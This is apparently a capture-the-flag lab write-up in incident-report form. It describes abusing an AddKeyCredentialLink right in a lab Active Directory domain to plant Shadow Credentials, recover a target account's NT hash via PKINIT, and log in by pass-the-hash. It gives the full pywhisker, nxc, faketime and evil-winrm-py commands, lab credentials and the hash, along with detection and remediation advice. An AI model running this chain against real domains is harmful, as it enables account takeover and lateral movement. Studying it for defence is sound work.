---
subtitle: Shadowy technique
Type of vulnerabilities: Shadow Credentials via AddKeyCredentialLink, Kerberos PKINIT abuse
author: Menoret Titouan, Hamet Hugo
---

## Executive Summary

The `a.nozer` account holds an `AddKeyCredentialLink` ACL right over the `k.cheh` account, as revealed by BloodHound. This right was abused to register Shadow Credentials on `k.cheh`, yielding its NT hash and allowing direct authentication on `PROCYON` without ever knowing the cleartext password.

## Investigation & Technical Analysis

### Technical Incident Overview

Abuse of the `AddKeyCredentialLink` ACL right to register a Shadow Credential (certificate-based key) on a target account, then use PKINIT/UnPAC-the-hash to recover its NT hash and authenticate as that account.

### Scope & Methodology

> **Prerequisites:**  
> -> Credentials: `a.nozer:F3nR1rS3c!`  
> -> Target: `k.cheh` (lives on `PROCYON`, `10.42.0.106`)

Tools used: `BloodHound`, `pywhisker`, `nxc smb`, `evil-winrm-py`, `faketime`/`rdate`.

### Attack Chain & Detailed Findings

BloodHound analysis of `a.nozer`'s outbound ACL edges surfaces an `AddKeyCredentialLink` right over `k.cheh`:

![\[a.nozer\@HOUNDLABS.EPI\]\(pwn\) \<AddKeyCredentialLink\>-> \[k.cheh\@HOUNDLABS.EPI\]](../Screenshots/Pasted%20image%2020261021015107.png)

> BloodHound query: `MATCH p=(u:User {objectid: "S-1-5-21-3960653063-48562614-2573637572-1175"})-[r1]->(n) WHERE r1.isacl=true RETURN p`

This right can be abused to create [Shadow Credentials](https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials):

```
$ pywhisker -d 10.42.0.42 -u a.nozer -p "F3nR1rS3c!" --target k.cheh --action "add"
```

This generates a certificate/key pair (`VY2uOfs5.pfx`, `VY2uOfs5_cert.pem`, `VY2uOfs5_priv.pem`) tied to `k.cheh`'s new key credential.

Using these files, we attempt to enumerate shares on `PROCYON` (`10.42.0.106`), the machine `k.cheh` is active on:

```
$ nxc smb 10.42.0.106 --shares -u k.cheh --pem-cert VY2uOfs5_cert.pem --pem-key VY2uOfs5_priv.pem
```

As before, a time skew with the domain controller requires syncing the clock before authentication succeeds:

```
$ faketime "$(rdate -n 10.42.0.42 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh
```

Retrying the command under the synced clock returns the NT hash recovered via PKINIT:

```
SMB         10.42.0.106     445    PROCYON          [+] HOUNDLABS.EPI\k.cheh:09e3211f6f68ae3c65eb5a091e70e49b
```

✅ Using this hash, we connect as `k.cheh` on `PROCYON` and retrieve the flag:

```
$ NTHASH=09e3211f6f68ae3c65eb5a091e70e49b
$ evil-winrm-py --ip 10.42.0.106 -u k.cheh --hash $NTHASH
evil-winrm-py PS> type /Users/k.cheh/Desktop/flag16.txt
```

### Root Cause Analysis

The `a.nozer` account was granted an excessive `AddKeyCredentialLink` ACL right over `k.cheh`, allowing registration of an attacker-controlled certificate as an authentication key without needing `k.cheh`'s password.

### Indicators of Compromise

- Abused ACL: `AddKeyCredentialLink` (`a.nozer` → `k.cheh`)
- Attacker-generated key material: `VY2uOfs5.pfx`, `VY2uOfs5_cert.pem`, `VY2uOfs5_priv.pem`
- Recovered hash: `k.cheh:09e3211f6f68ae3c65eb5a091e70e49b`
- Compromised host: `PROCYON` (10.42.0.106)

## Impact Analysis

Estimated CVSS: **High** (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N) — a non-privileged ACL abuse chain leads to full credential takeover of another domain account without password cracking.

## Remediation & Recommendations

- Audit and restrict `AddKeyCredentialLink` (and other write-ACL) rights granted to standard user accounts; this right should be reserved for legitimate delegated administration.
- Monitor for unexpected `msDS-KeyCredentialLink` attribute modifications on sensitive accounts.
- Enforce accurate time synchronization across the domain to reduce reliance on workarounds like `faketime`/`rdate`, which can also mask abnormal client clock skew as an indicator.
